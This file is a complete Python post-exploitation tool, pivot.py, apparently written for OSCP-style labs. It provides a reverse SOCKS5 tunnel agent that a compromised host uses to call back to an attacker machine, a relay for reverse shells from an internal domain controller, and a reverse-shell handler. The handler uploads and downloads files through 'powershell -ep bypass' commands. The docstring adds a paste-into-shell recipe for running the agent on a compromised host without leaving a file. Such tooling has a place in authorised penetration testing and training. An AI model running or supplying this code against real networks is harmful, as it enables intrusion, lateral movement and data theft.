#!/usr/bin/env python3
"""
pivot.py - single-file reverse SOCKS5 pivot (Ligolo-ng / chisel replacement)

  Author: @Alh1nai  (https://github.com/Alh1nai)

WHY THIS EXISTS
  ligolo-ng needs a TAP driver + admin rights on the pivot host, and when it
  breaks mid-exam you are left with nothing. This is pure Python 3 stdlib:
  one file, no dependencies, no driver, no admin, works on Linux/Windows/macOS.
  It connects OUT (reverse), so it survives NAT and egress-firewall rules that
  kill a bind-style listener.

USAGE

  On your Kali box (attacker side):
      python3 pivot.py server --port 9001 --socks-port 1080

  On the pivot host (the box you already have a shell on):
      python3 pivot.py agent --connect 10.10.14.5:9001

  Then from another terminal on Kali:
      # one-shot test
      proxychains4 nmap -sT -Pn -p 445 10.10.10.10
      # or without proxychains at all:
      curl --socks5-hostname 127.0.0.1:1080 http://10.10.10.10/

  proxychains4.conf, last line:
      socks5  127.0.0.1 1080

  NOTE: nmap must use -sT (connect scan). SOCKS5 has no raw-socket support,
  so -sS / SYN scans and ICMP will not traverse the tunnel. Same limitation
  as ligolo/chisel.

DEPLOY WITHOUT A FILE (paste into a shell on the pivot):
      python3 - <<'PYEOF'
      <contents of this file>
      import sys; sys.argv = ['pivot.py', 'agent', '--connect', '10.10.14.5:9001']
      main()
      PYEOF

PROTOCOL (for the PowerShell agent in pivot.ps1 - they interoperate)
      handshake : b'PVT1\\x00'
      frame     : [type:1][stream_id:4 BE][len:4 BE][payload:len]
        T_CONNECT    0x01  server->agent  payload = addr+port (socks5 style)
        T_CONNECT_OK 0x02  agent->server  payload = \\x00 ok / \\x01 fail
        T_DATA       0x03  both           payload = raw bytes
        T_CLOSE      0x04  both           payload = empty
"""

import argparse
import socket
import struct
import sys
import threading
import time

MAGIC = b'PVT1\x00'

T_CONNECT = 0x01
T_CONNECT_OK = 0x02
T_DATA = 0x03
T_CLOSE = 0x04
T_REVERSE_CONNECT = 0x05   # agent -> server : "a client hit my listener, dial 127.0.0.1:port"

ATYP_IPV4 = 0x01
ATYP_DOMAIN = 0x03
ATYP_IPV6 = 0x04

RECV = 65536


# ── helpers ───────────────────────────────────────────────────────────

def log(*parts):
    sys.stderr.write(' '.join(str(p) for p in parts) + '\n')
    sys.stderr.flush()


def recvall(sock, n):
    """Read exactly n bytes, or None if the peer closed early."""
    buf = bytearray()
    while len(buf) < n:
        try:
            chunk = sock.recv(n - len(buf))
        except OSError:
            return None
        if not chunk:
            return None
        buf += chunk
    return bytes(buf)


def send_frame(sock, lock, ftype, sid, payload=b''):
    hdr = struct.pack('>BII', ftype, sid, len(payload))
    try:
        with lock:
            sock.sendall(hdr + payload)
    except OSError:
        return False
    return True


def read_frame(sock):
    """Read one frame. Returns (type, sid, payload) or None on EOF."""
    hdr = recvall(sock, 9)
    if not hdr:
        return None
    ftype, sid, plen = struct.unpack('>BII', hdr)
    if plen > 64 * 1024 * 1024:      # sanity: refuse absurd lengths
        return None
    payload = recvall(sock, plen) if plen else b''
    if payload is None:
        return None
    return ftype, sid, payload


def pack_addr(atyp, addr, port):
    if atyp == ATYP_IPV4:
        return bytes([ATYP_IPV4]) + socket.inet_aton(addr) + struct.pack('>H', port)
    if atyp == ATYP_IPV6:
        return (bytes([ATYP_IPV6]) + socket.inet_pton(socket.AF_INET6, addr)
                + struct.pack('>H', port))
    raw = addr.encode('utf-8')
    return bytes([ATYP_DOMAIN, len(raw)]) + raw + struct.pack('>H', port)


def unpack_addr(payload):
    atyp = payload[0]
    if atyp == ATYP_IPV4:
        addr, off = socket.inet_ntoa(payload[1:5]), 5
    elif atyp == ATYP_IPV6:
        addr, off = socket.inet_ntop(socket.AF_INET6, payload[1:17]), 17
    elif atyp == ATYP_DOMAIN:
        n = payload[1]
        addr, off = payload[2:2 + n].decode('utf-8', 'replace'), 2 + n
    else:
        raise ValueError('unsupported ATYP %d' % atyp)
    port = struct.unpack('>H', payload[off:off + 2])[0]
    return addr, port


def tune(sock):
    try:
        sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    except OSError:
        pass


# ── agent: runs on the pivot host ─────────────────────────────────────

class Agent:
    """Dials back to the attacker and serves CONNECT requests on command."""

    def __init__(self, host, port, verbose=False, revport=None, rev_forward=None):
        self.host = host
        self.port = port
        self.verbose = verbose
        self.revport = revport
        self.rev_forward = rev_forward or revport
        self.sock = None
        self.send_lock = threading.Lock()
        self.streams = {}          # sid -> socket to the real target
        self.stream_locks = {}     # sid -> write lock for that socket
        self.lock = threading.Lock()
        self._rev_sid = 0x40000000    # reverse streams start at a high offset

    def run(self):
        if self.revport is not None:
            threading.Thread(target=self._rev_listener, daemon=True).start()
        while True:
            try:
                self.connect()
                self.serve()
            except Exception as exc:                    # noqa: BLE001 - stay alive
                if self.verbose:
                    log('[-] agent: %r' % (exc,))
            self._teardown_all()
            log('[*] reconnecting to %s:%d in 5s' % (self.host, self.port))
            time.sleep(5)

    def connect(self):
        s = socket.create_connection((self.host, self.port), timeout=20)
        s.settimeout(None)
        tune(s)
        s.sendall(MAGIC)
        self.sock = s
        log('[+] connected to %s:%d' % (self.host, self.port))

    def serve(self):
        while True:
            frame = read_frame(self.sock)
            if frame is None:
                raise ConnectionError('server closed the tunnel')
            ftype, sid, payload = frame
            if ftype == T_CONNECT:
                threading.Thread(target=self._do_connect,
                                 args=(sid, payload), daemon=True).start()
            elif ftype == T_DATA:
                self._write_local(sid, payload)
            elif ftype == T_CLOSE:
                self._close_stream(sid, notify=False)
            elif ftype == T_CONNECT_OK:
                if payload[:1] == b'\x01':
                    self._close_stream(sid, notify=False)

    def _write_local(self, sid, data):
        with self.lock:
            s = self.streams.get(sid)
            lk = self.stream_locks.get(sid)
        if not s or not lk:
            return
        try:
            with lk:
                s.sendall(data)
        except OSError:
            self._close_stream(sid)

    def _do_connect(self, sid, payload):
        try:
            addr, port = unpack_addr(payload)
            s = socket.create_connection((addr, port), timeout=15)
            s.settimeout(None)
            tune(s)
            with self.lock:
                self.streams[sid] = s
                self.stream_locks[sid] = threading.Lock()
            send_frame(self.sock, self.send_lock, T_CONNECT_OK, sid, b'\x00')
            if self.verbose:
                log('[+] stream %d -> %s:%d' % (sid, addr, port))
            threading.Thread(target=self._pump, args=(sid, s), daemon=True).start()
        except Exception as exc:                        # noqa: BLE001
            if self.verbose:
                log('[-] stream %d failed: %r' % (sid, exc))
            send_frame(self.sock, self.send_lock, T_CONNECT_OK, sid, b'\x01')

    def _pump(self, sid, s):
        try:
            while True:
                data = s.recv(RECV)
                if not data:
                    break
                if not send_frame(self.sock, self.send_lock, T_DATA, sid, data):
                    break
        except OSError:
            pass
        finally:
            self._close_stream(sid)

    def _close_stream(self, sid, notify=True):
        with self.lock:
            s = self.streams.pop(sid, None)
            self.stream_locks.pop(sid, None)
        if s:
            try:
                s.close()
            except OSError:
                pass
        if notify and self.sock:
            send_frame(self.sock, self.send_lock, T_CLOSE, sid)

    def _teardown_all(self):
        with self.lock:
            socks = list(self.streams.values())
            self.streams.clear()
            self.stream_locks.clear()
        for s in socks:
            try:
                s.close()
            except OSError:
                pass
        if self.sock:
            try:
                self.sock.close()
            except OSError:
                pass
            self.sock = None

    # -- reverse port forward: listen on the pivot for DC shells ---------

    def _rev_listener(self):
        """Listen on revport for the DC (or anyone on the internal net)."""
        ls = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        ls.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            ls.bind(('0.0.0.0', self.revport))
            ls.listen(16)
            log('[+] reverse listener on 0.0.0.0:%d' % self.revport)
            log('    DC reverse shell -> connect to PIVOT_IP:%d' % self.revport)
        except OSError as exc:
            log('[-] revport %d: %r — skipping reverse' % (self.revport, exc))
            return
        while True:
            try:
                conn, addr = ls.accept()
            except OSError:
                return
            tune(conn)
            if self.verbose:
                log('[+] reverse accept from %s:%d' % (addr[0], addr[1]))
            threading.Thread(target=self._rev_accept, args=(conn,), daemon=True).start()

    def _rev_accept(self, conn):
        if not self.sock:
            conn.close()
            return
        with self.lock:
            self._rev_sid += 1
            sid = self._rev_sid
            self.streams[sid] = conn
            self.stream_locks[sid] = threading.Lock()
        send_frame(self.sock, self.send_lock, T_REVERSE_CONNECT, sid,
                   struct.pack('>H', self.rev_forward))
        if self.verbose:
            log('[+] reverse stream %d active' % sid)
        threading.Thread(target=self._pump, args=(sid, conn), daemon=True).start()


# ── server: runs on the attacker box ──────────────────────────────────

class Server:
    """Accepts one agent, then exposes a local SOCKS5 proxy over that tunnel."""

    def __init__(self, port, bind, socks_host, socks_port, verbose=False):
        self.port = port
        self.bind = bind
        self.socks_host = socks_host
        self.socks_port = socks_port
        self.verbose = verbose

        self.agent = None
        self.send_lock = threading.Lock()
        self.streams = {}          # sid -> local SOCKS client socket
        self.lock = threading.Lock()
        self.pending = {}          # sid -> {'ev': Event, 'ok': bool}
        self.sid_counter = 0

    # -- lifecycle ----------------------------------------------------

    def run(self):
        threading.Thread(target=self._agent_listener, daemon=True).start()
        self._socks_listener()

    def _agent_listener(self):
        ls = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        ls.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        ls.bind((self.bind, self.port))
        ls.listen(4)
        log('[*] waiting for agent on %s:%d' % (self.bind, self.port))
        while True:
            conn, addr = ls.accept()
            tune(conn)
            try:
                if recvall(conn, len(MAGIC)) != MAGIC:
                    log('[-] %s:%d sent a bad handshake - dropped' % (addr[0], addr[1]))
                    conn.close()
                    continue
            except OSError:
                conn.close()
                continue
            with self.lock:
                self.agent = conn
            log('[+] agent connected from %s:%d' % (addr[0], addr[1]))
            try:
                self._agent_reader(conn)
            except Exception as exc:                    # noqa: BLE001
                log('[-] agent loop: %r' % (exc,))
            with self.lock:
                self.agent = None
            self._drop_all_streams()
            log('[*] agent gone - waiting for the next one')

    def _socks_listener(self):
        ls = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        ls.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        ls.bind((self.socks_host, self.socks_port))
        ls.listen(128)
        log('[*] SOCKS5 proxy up on %s:%d' % (self.socks_host, self.socks_port))
        log('[*] proxychains4.conf  ->  socks5 %s %d' % (self.socks_host, self.socks_port))
        while True:
            try:
                conn, addr = ls.accept()
            except OSError:
                continue
            tune(conn)
            threading.Thread(target=self._socks_session,
                             args=(conn, addr), daemon=True).start()

    # -- agent -> us ---------------------------------------------------

    def _agent_reader(self, conn):
        while True:
            frame = read_frame(conn)
            if frame is None:
                return
            ftype, sid, payload = frame
            if ftype == T_CONNECT_OK:
                entry = self.pending.get(sid)
                if entry:
                    entry['ok'] = payload[:1] == b'\x00'
                    entry['ev'].set()
            elif ftype == T_DATA:
                self._write_client(sid, payload)
            elif ftype == T_CLOSE:
                self._close_stream(sid, notify=False)
            elif ftype == T_REVERSE_CONNECT:
                port = struct.unpack('>H', payload[:2])[0]
                self._do_reverse_connect(sid, port)

    def _write_client(self, sid, data):
        with self.lock:
            s = self.streams.get(sid)
        if not s:
            return
        try:
            s.sendall(data)
        except OSError:
            self._close_stream(sid)

    # -- our local SOCKS5 clients -------------------------------------

    def _socks_session(self, conn, addr):
        sid = None
        try:
            sid = self._socks_handshake(conn)
            if sid is None:
                return
            self._pump_client(sid, conn)
        except OSError:
            pass
        finally:
            if sid is not None:
                self._close_stream(sid)
            try:
                conn.close()
            except OSError:
                pass

    def _socks_handshake(self, conn):
        """Negotiate SOCKS5, ask the agent to dial, return the stream id."""
        head = recvall(conn, 2)
        if not head or head[0] != 0x05:
            return None
        nmeth = head[1]
        if recvall(conn, nmeth) is None:
            return None
        conn.sendall(b'\x05\x00')            # no auth

        req = recvall(conn, 4)
        if not req:
            return None
        _, cmd, _, atyp = req
        if cmd != 0x01:                      # CONNECT only
            conn.sendall(b'\x05\x07\x00\x01' + b'\x00' * 6)
            return None

        if atyp == ATYP_IPV4:
            raw = recvall(conn, 4)
            if not raw:
                return None
            host = socket.inet_ntoa(raw)
        elif atyp == ATYP_DOMAIN:
            n = recvall(conn, 1)
            if not n:
                return None
            raw = recvall(conn, n[0])
            if not raw:
                return None
            host = raw.decode('utf-8', 'replace')
        elif atyp == ATYP_IPV6:
            raw = recvall(conn, 16)
            if not raw:
                return None
            host = socket.inet_ntop(socket.AF_INET6, raw)
        else:
            conn.sendall(b'\x05\x08\x00\x01' + b'\x00' * 6)
            return None

        prt = recvall(conn, 2)
        if not prt:
            return None
        port = struct.unpack('>H', prt)[0]

        with self.lock:
            if not self.agent:
                conn.sendall(b'\x05\x03\x00\x01' + b'\x00' * 6)   # net unreachable
                return None
            self.sid_counter += 1
            sid = self.sid_counter
            entry = {'ev': threading.Event(), 'ok': False}
            self.pending[sid] = entry
            self.streams[sid] = conn

        if self.verbose:
            log('[*] socks -> %s:%d  (stream %d)' % (host, port, sid))

        payload = pack_addr(atyp, host, port)
        if not send_frame(self.agent, self.send_lock, T_CONNECT, sid, payload):
            self._drop_pending(sid)
            conn.sendall(b'\x05\x03\x00\x01' + b'\x00' * 6)
            return None

        if not entry['ev'].wait(25) or not entry['ok']:
            self._drop_pending(sid)
            conn.sendall(b'\x05\x05\x00\x01' + b'\x00' * 6)       # conn refused
            return None

        self.pending.pop(sid, None)
        conn.sendall(b'\x05\x00\x00\x01' + b'\x00' * 6)           # success
        return sid

    def _pump_client(self, sid, conn):
        while True:
            data = conn.recv(RECV)
            if not data:
                return
            if not self.agent:
                return
            if not send_frame(self.agent, self.send_lock, T_DATA, sid, data):
                return

    # -- cleanup -------------------------------------------------------

    def _do_reverse_connect(self, sid, port):
        """Agent got a connection on its revport — connect to our local nc."""
        try:
            s = socket.create_connection(('127.0.0.1', port), timeout=15)
            s.settimeout(None)
            tune(s)
        except OSError:
            send_frame(self.agent, self.send_lock, T_CONNECT_OK, sid, b'\x01')
            log('[-] reverse stream %d: port %d unreachable on localhost' % (sid, port))
            return
        # Register the stream SYNCHRONOUSLY before any pump thread starts,
        # so T_DATA from the agent (shell output) always finds it.
        with self.lock:
            self.streams[sid] = s
        send_frame(self.agent, self.send_lock, T_CONNECT_OK, sid, b'\x00')
        log('[+] reverse stream %d: agent -> localhost:%d' % (sid, port))
        # Pump in a thread — reads commands from our nc and sends them to the agent.
        # _agent_reader stays unblocked for incoming T_DATA (shell output).
        def pump_and_close():
            try:
                self._pump_client(sid, s)
            finally:
                self._close_stream(sid)
        threading.Thread(target=pump_and_close, daemon=True).start()

    def _close_stream(self, sid, notify=True):
        with self.lock:
            s = self.streams.pop(sid, None)
            self.pending.pop(sid, None)
        if s:
            try:
                s.close()
            except OSError:
                pass
        if notify and self.agent:
            send_frame(self.agent, self.send_lock, T_CLOSE, sid)

    def _drop_pending(self, sid):
        with self.lock:
            self.pending.pop(sid, None)
            s = self.streams.pop(sid, None)
        if s:
            try:
                s.close()
            except OSError:
                pass

    def _drop_all_streams(self):
        with self.lock:
            socks = list(self.streams.values())
            self.streams.clear()
            self.pending.clear()
        for s in socks:
            try:
                s.close()
            except OSError:
                pass


# ── shell (interactive reverse shell with upload/download) ────────────

UPLOAD_CHUNK = 384 * 1024   # 384 KiB of raw → ~512 KiB base64 per chunk


class ShellSession:
    """Interactive reverse shell with evil-winrm-style upload/download.

    Usage instead of 'nc -lvnp PORT':
        python3 pivot.py shell --listen 4444

    Commands:
        upload <localfile> [<remotepath>]
            Upload a file to the target through the tunnel.
            Default remote: C:\\Windows\\Temp\\<basename>

        download <remotefile> [<localpath>]
            Download a file from the target.
            Default local: ./<basename>

        exit / quit
            Close the session.

    Everything else is sent verbatim to the remote shell.
    """

    def __init__(self, listen_port, verbose=False):
        self.port = listen_port
        self.verbose = verbose
        self._conn = None
        self._send_lock = threading.Lock()

    def run(self):
        ls = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        ls.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        ls.bind(('127.0.0.1', self.port))
        ls.listen(1)
        log('[*] shell listening on 127.0.0.1:%d' % self.port)
        log('[*] (use upload <file> and download <file> inside the shell)')
        conn, addr = ls.accept()
        tune(conn)
        self._conn = conn
        log('[+] reverse shell connected from %s:%d' % (addr[0], addr[1]))
        self._interact()

    def _interact(self):
        """Bidirectional I/O: stdin → shell, shell → stdout, intercepting commands."""
        stop = threading.Event()

        def reader():
            """Read from the shell and print."""
            buf = b''
            try:
                while not stop.is_set():
                    data = self._conn.recv(65536)
                    if not data:
                        break
                    buf += data
                    while b'\n' in buf:
                        line, buf = buf.split(b'\n', 1)
                        sys.stdout.write('  ' + line.decode('utf-8', 'replace') + '\n')
                        sys.stdout.flush()
            except OSError:
                pass
            finally:
                stop.set()

        threading.Thread(target=reader, daemon=True).start()

        try:
            while not stop.is_set():
                try:
                    raw = input()
                except (EOFError, KeyboardInterrupt):
                    break
                if not raw:
                    continue
                cmd = raw.strip()
                if cmd in ('exit', 'quit'):
                    break
                if cmd.startswith('upload '):
                    self._cmd_upload(cmd)
                elif cmd.startswith('download '):
                    self._cmd_download(cmd)
                else:
                    self._send(cmd + '\n')
        finally:
            stop.set()
            try:
                self._conn.close()
            except OSError:
                pass

    def _send(self, text):
        try:
            with self._send_lock:
                self._conn.sendall(text.encode('utf-8'))
        except OSError:
            pass

    def _recv_until(self, marker, timeout=30):
        """Read from conn until marker bytes appear, return everything read."""
        buf = b''
        deadline = time.time() + timeout
        while time.time() < deadline:
            try:
                data = self._conn.recv(65536)
            except OSError:
                return buf
            if not data:
                return buf
            buf += data
            if marker in buf:
                break
        return buf

    # -- upload ----------------------------------------------------------

    def _cmd_upload(self, cmd):
        parts = cmd.split()
        local = parts[1]
        if len(parts) > 2:
            remote = parts[2]
        else:
            remote = r'C:\Windows\Temp\%s' % local.split('/')[-1].split('\\')[-1]

        try:
            with open(local, 'rb') as f:
                data = f.read()
        except OSError as exc:
            log('[-] upload: cannot read %s: %s' % (local, exc))
            return

        size = len(data)
        b64 = __import__('base64').b64encode(data).decode('ascii')
        log('[*] uploading %s (%d bytes) -> %s' % (local, size, remote))

        # For small files, one-shot
        if len(b64) < 8000:
            cmd = ('powershell -ep bypass -c '
                   '"$d=\'%s\';[IO.File]::WriteAllBytes(\'%s\',[Convert]::FromBase64String($d))"\n'
                   % (b64, remote))
            self._send(cmd)
            time.sleep(0.5)
            self._send('echo UPLOAD_DONE\n')
            self._recv_until(b'UPLOAD_DONE', timeout=15)
            log('[+] upload complete')
            return

        # Chunked for large files
        log('[*] large file — sending in %d KiB chunks' % (UPLOAD_CHUNK // 1024))
        self._send('powershell -ep bypass -c "$d=\'\'"\n')
        time.sleep(0.3)

        offset = 0
        chunk_no = 0
        while offset < len(b64):
            chunk = b64[offset:offset + UPLOAD_CHUNK]
            escaped = chunk.replace("'", "''")
            self._send('$d+=\'%s\'\n' % escaped)
            offset += UPLOAD_CHUNK
            chunk_no += 1
            if chunk_no % 10 == 0:
                log('[*]  chunk %d/%d' % (chunk_no,
                    (len(b64) + UPLOAD_CHUNK - 1) // UPLOAD_CHUNK))
            time.sleep(0.05)

        self._send('[IO.File]::WriteAllBytes(\'%s\',[Convert]::FromBase64String($d))\n' % remote)
        self._send('echo UPLOAD_DONE\n')
        self._recv_until(b'UPLOAD_DONE', timeout=60)
        log('[+] upload complete')

    # -- download --------------------------------------------------------

    def _cmd_download(self, cmd):
        parts = cmd.split()
        remote = parts[1]
        if len(parts) > 2:
            local = parts[2]
        else:
            local = remote.split('/')[-1].split('\\')[-1]

        log('[*] downloading %s -> %s' % (remote, local))

        # Use PowerShell to read + base64, bracketed with markers
        read_cmd = (
            'echo DOWN_START;'
            '[Convert]::ToBase64String([IO.File]::ReadAllBytes(\'%s\'));'
            'echo DOWN_END\n' % remote
        )
        self._send('powershell -ep bypass -c "%s"\n' % read_cmd)

        # Collect output until DOWN_END
        buf = b''
        deadline = time.time() + 30
        while time.time() < deadline:
            try:
                data = self._conn.recv(65536)
            except OSError:
                break
            if not data:
                break
            buf += data
            if b'DOWN_END' in buf:
                break

        # Extract base64 between markers
        text = buf.decode('utf-8', 'replace')
        start = text.find('DOWN_START')
        end = text.find('DOWN_END')
        if start == -1 or end == -1:
            log('[-] download: could not find file content in output')
            if self.verbose:
                log('    raw output: %s' % text[:500])
            return

        b64 = text[start + len('DOWN_START'):end].strip()
        # Strip PowerShell noise (prompts, progress lines)
        clean = ''.join(c for c in b64 if c in
                        'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=')
        try:
            raw = __import__('base64').b64decode(clean)
        except Exception as exc:
            log('[-] download: base64 decode failed: %s' % exc)
            return

        try:
            with open(local, 'wb') as f:
                f.write(raw)
        except OSError as exc:
            log('[-] download: cannot write %s: %s' % (local, exc))
            return

        log('[+] download complete: %s (%d bytes)' % (local, len(raw)))


# ── entry point ───────────────────────────────────────────────────────

def parse_hostport(value, default_port=None):
    if ':' in value:
        host, _, port = value.rpartition(':')
        return host, int(port)
    if default_port is None:
        raise argparse.ArgumentTypeError('expected HOST:PORT, got %r' % value)
    return value, default_port


def main():
    ap = argparse.ArgumentParser(
        description='Single-file reverse SOCKS5 pivot for OSCP.',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    ap.add_argument('-v', '--verbose', action='store_true')
    sub = ap.add_subparsers(dest='mode', required=True)

    srv = sub.add_parser('server', help='run on Kali (attacker)')
    srv.add_argument('--port', type=int, default=9001,
                     help='port to receive the agent on (default 9001)')
    srv.add_argument('--bind', default='0.0.0.0', help='agent listen address')
    srv.add_argument('--socks-host', default='127.0.0.1')
    srv.add_argument('--socks-port', type=int, default=1080)
    srv.add_argument('-v', '--verbose', action='store_true')

    ag = sub.add_parser('agent', help='run on the pivot host')
    ag.add_argument('--connect', required=True, metavar='HOST:PORT',
                    help='where to call back to, e.g. 10.10.14.5:9001')
    ag.add_argument('--revport', default=None, metavar='PORT[:FWD]',
                    help='listen on PORT on the pivot; forward incoming connections '
                         'to server\'s localhost:FWD (default = PORT). '
                         'Example: --revport 4444   (agent listens :4444 → server :4444)'
                         ' or --revport 4444:4445 (agent listens :4444 → server :4445)')
    ag.add_argument('-v', '--verbose', action='store_true')

    sh = sub.add_parser('shell', help='interactive reverse shell with upload/download')
    sh.add_argument('--listen', type=int, default=4444,
                    help='port to listen on (default 4444)')
    sh.add_argument('-v', '--verbose', action='store_true')

    args = ap.parse_args()

    if args.mode == 'server':
        Server(args.port, args.bind, args.socks_host, args.socks_port,
               args.verbose).run()
    elif args.mode == 'shell':
        ShellSession(args.listen, args.verbose).run()
    else:
        host, port = parse_hostport(args.connect)
        revport = rev_forward = None
        if args.revport:
            parts = args.revport.split(':')
            revport = int(parts[0])
            rev_forward = int(parts[1]) if len(parts) > 1 else revport
        Agent(host, port, args.verbose, revport, rev_forward).run()


if __name__ == '__main__':
    try:
        main()
    except KeyboardInterrupt:
        log('\n[*] bye')
